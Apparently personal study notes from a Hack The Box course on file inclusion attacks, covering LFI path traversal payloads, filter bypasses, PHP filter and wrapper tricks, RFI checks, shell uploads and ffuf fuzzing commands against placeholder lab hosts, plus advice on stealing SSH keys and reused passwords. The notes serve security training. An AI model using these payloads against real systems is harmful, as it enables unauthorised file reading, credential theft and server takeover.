### Intro To File Inclusion

-The most common place we usually find LFI within is templating engines. In order to have most of the web application looking the same when navigating between pages, a templating engine displays a page that shows the common static parts, such as the `header`, `navigation bar`, and `footer`, and then dynamically loads other content that changes between pages. Otherwise, every page on the server would need to be modified when changes are made to any of the static parts. This is why we often see a parameter like `/index.php?page=about`, where `index.php` sets static content (e.g. header/footer), and then only pulls the dynamic content specified in the parameter, which in this case may be read from a file called `about.php`. As we have control over the `about` portion of the request, it may be possible to have the web application grab other files and display them on the page.
Like -> ?language=es

### Local File Inclusion (LFI)
##### Basic LFI
-?language=/etc/passwd
-?language=C:\Windows\boot.ini 
##### Path Traversal
![[Pasted image 20261104035352.png]]
In the second case things will be different. if we attempt to read `/etc/passwd`, then the path passed to `include()` would be (`./languages//etc/passwd`), and as this file does not exist, we will not be able to read anything:
We can bypass it by using relative paths. To do so, we can add `../` before our file name, which refers to the parent directory. For example, if the full path of the languages directory is `/var/www/html/languages/`, then using `../index.php` would refer to the `index.php` file on the parent directory (i.e. `/var/www/html/index.php`).
So It will be ../../../../etc/passwd

##### Task
-Using the file inclusion find the name of a user on the system that starts with "b".
/../../../../etc/passwd

-Submit the contents of the flag.txt file located in the /usr/share/flags directory.
?language=../../../../usr/share/flags/flag.txt

### Basic Bypasses
Sometimes web apps implement some kind of protection so there are some ways to bypass those.
- ....// it will result in ../ (../ once is stripped) we can continue this chain depending on the protection like we can use ......///
- Encoding
- To find the approved path, we can examine the requests sent by the existing forms, and see what path they use for the normal web functionality. Furthermore, we can fuzz web directories under the same path, and try different ones until we get a match. To bypass this, we may use path traversal and start our payload with the approved path, and then use `../` to go back to the root directory and read the file we specify, as follows: ?language=./languages/../../../../etc/passwd

##### Task
?language=languages/....//....//....//....//....//....//....//etc/passwd

### PHP Filters
If we identify an LFI vulnerability in PHP web applications, then we can utilize different [PHP Wrappers](https://www.php.net/manual/en/wrappers.php.php) to be able to extend our LFI exploitation, and even potentially reach remote code execution.
The `resource` parameter is required for filter wrappers, and with it we can specify the stream we would like to apply the filter on (e.g. a local file), while the `read` parameter can apply different filters on the input resource, so we can use it to specify which filter we want to apply on our resource.

-First step will be fuzing for php filters 
```
ffuf -w /opt/useful/seclists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://<SERVER_IP>:<PORT>/FUZZ.php
```
-Once we have a list of potential PHP files we want to read, we can start disclosing their sources with the `base64` PHP filter. Let's try to read the source code of `config.php` using the base64 filter, by specifying `convert.base64-encode` for the `read` parameter and `config` for the `resource` parameter, as follows:
```
php://filter/read=convert.base64-encode/resource=config
```

### PHP Wrappers
```
So far in this module, we have been exploiting file inclusion vulnerabilities to disclose local files through various methods. From this section, we will start learning how we can use file inclusion vulnerabilities to execute code on the back-end servers and gain control over them.

We can use many methods to execute remote commands, each of which has a specific use case, as they depend on the back-end language/framework and the vulnerable function's capabilities. One easy and common method for gaining control over the back-end server is by enumerating user credentials and SSH keys, and then use those to login to the back-end server through SSH or any other remote session. For example, we may find the database password in a file like `config.php`, which may match a user's password in case they re-use the same password. Or we can check the `.ssh` directory in each user's home directory, and if the read privileges are not set properly, then we may be able to grab their private key (`id_rsa`) and use it to SSH into the system.
```

##### Data Wrapper
![[Pasted image 20261104060208.png]]
https://academy.hackthebox.com/app/module/23/section/253
READ IT MUST


### Remote File Include (RFI)
![[Pasted image 20261104062730.png]]

##### Verify If It Is Working
```
http://<SERVER_IP>:<PORT>/index.php?language=http://127.0.0.1:80/index.php
```

### LFI ad File Uploads
##### Image upload
1) First create shell like echo shell > shell.png
2) Check file path ```
<img src="/profile_images/shell.gif" class="profile-image" id="profile-image">
Then use LFI to navigate and display on web.

```
```
##### ZIP Upload

##### Phar
![[Pasted image 20261104065741.png]]

### Log Poisoning
https://academy.hackthebox.com/app/module/23/section/252


### Automated Scan
```
ffuf -w /opt/useful/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?FUZZ=value' -fs 2287
```

```
ffuf -w /opt/useful/seclists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?language=FUZZ' -fs 2287
```

Fuzzing Server Files
```
ffuf -w /opt/useful/seclists/Discovery/Web-Content/default-web-root-directory-linux.txt:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ/index.php' -fs 2287
```

#### Server Logs/Configurations

As we have seen in the previous section, we need to be able to identify the correct logs directory to be able to perform the log poisoning attacks we discussed. Furthermore, as we just discussed, we may also need to read the server configurations to be able to identify the server webroot path and other important information (like the logs path!).

To do so, we may also use the [LFI-Jhaddix.txt](https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/LFI/LFI-Jhaddix.txt) wordlist, as it contains many of the server logs and configuration paths we may be interested in. If we wanted a more precise scan, we can use this [wordlist for Linux](https://raw.githubusercontent.com/DragonJAR/Security-Wordlist/main/LFI-WordList-Linux) or this [wordlist for Windows](https://raw.githubusercontent.com/DragonJAR/Security-Wordlist/main/LFI-WordList-Windows), though they are not part of `seclists`, so we need to download them first. Let's try the Linux wordlist against our LFI vulnerability, and see what we get:

        shellsession
`e1ghtynine@htb[/htb]$ ffuf -w ./LFI-WordList-Linux:FUZZ -u 'http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ' -fs 2287 ...SNIP...  :: Method           : GET :: URL              : http://<SERVER_IP>:<PORT>/index.php?language=../../../../FUZZ :: Wordlist         : FUZZ: ./LFI-WordList-Linux :: Follow redirects : false :: Calibration      : false :: Timeout          : 10 :: Threads          : 40 :: Matcher          : Response status: 200,204,301,302,307,401,403,405 :: Filter           : Response size: 2287 ________________________________________________ /etc/hosts              [Status: 200, Size: 2461, Words: 636, Lines: 72] /etc/hostname           [Status: 200, Size: 2300, Words: 634, Lines: 66] /etc/login.defs         [Status: 200, Size: 12837, Words: 2271, Lines: 406] /etc/fstab              [Status: 200, Size: 2324, Words: 639, Lines: 66] /etc/apache2/apache2.conf [Status: 200, Size: 9511, Words: 1575, Lines: 292] /etc/issue.net          [Status: 200, Size: 2306, Words: 636, Lines: 66] ...SNIP... /etc/apache2/mods-enabled/status.conf [Status: 200, Size: 3036, Words: 715, Lines: 94] /etc/apache2/mods-enabled/alias.conf [Status: 200, Size: 3130, Words: 748, Lines: 89] /etc/apache2/envvars    [Status: 200, Size: 4069, Words: 823, Lines: 112] /etc/adduser.conf       [Status: 200, Size: 5315, Words: 1035, Lines: 153]`

As we can see, the scan returned over 60 results, many of which were not identified with the [LFI-Jhaddix.txt](https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/LFI/LFI-Jhaddix.txt) wordlist, which shows us that a precise scan is important in certain cases. Now, we can try reading any of these files to see whether we can get their content. We will read (`/etc/apache2/apache2.conf`), as it is a known path for the apache server configuration:

        shellsession
`e1ghtynine@htb[/htb]$ curl http://<SERVER_IP>:<PORT>/index.php?language=../../../../etc/apache2/apache2.conf ...SNIP...         ServerAdmin webmaster@localhost        DocumentRoot /var/www/html         ErrorLog ${APACHE_LOG_DIR}/error.log        CustomLog ${APACHE_LOG_DIR}/access.log combined ...SNIP...`

As we can see, we do get the default webroot path and the log path. However, in this case, the log path is using a global apache variable (`APACHE_LOG_DIR`), which are found in another file we saw above, which is (`/etc/apache2/envvars`), and we can read it to find the variable values:

        shellsession
`e1ghtynine@htb[/htb]$ curl http://<SERVER_IP>:<PORT>/index.php?language=../../../../etc/apache2/envvars ...SNIP... export APACHE_RUN_USER=www-data export APACHE_RUN_GROUP=www-data # temporary state file location. This might be changed to /run in Wheezy+1 export APACHE_PID_FILE=/var/run/apache2$SUFFIX/apache2.pid export APACHE_RUN_DIR=/var/run/apache2$SUFFIX export APACHE_LOCK_DIR=/var/lock/apache2$SUFFIX # Only /var/log/apache2 is handled by /etc/logrotate.d/apache2. export APACHE_LOG_DIR=/var/log/apache2$SUFFIX ...SNIP...`

As we can see, the (`APACHE_LOG_DIR`) variable is set to (`/var/log/apache2`), and the previous configuration told us that the log files are `/access.log` and `/error.log`, which have accessed in the previous section.

#### Tools
 [LFISuite](https://github.com/D35m0nd142/LFISuite), [LFiFreak](https://github.com/OsandaMalith/LFiFreak), and [liffy](https://github.com/mzfr/liffy)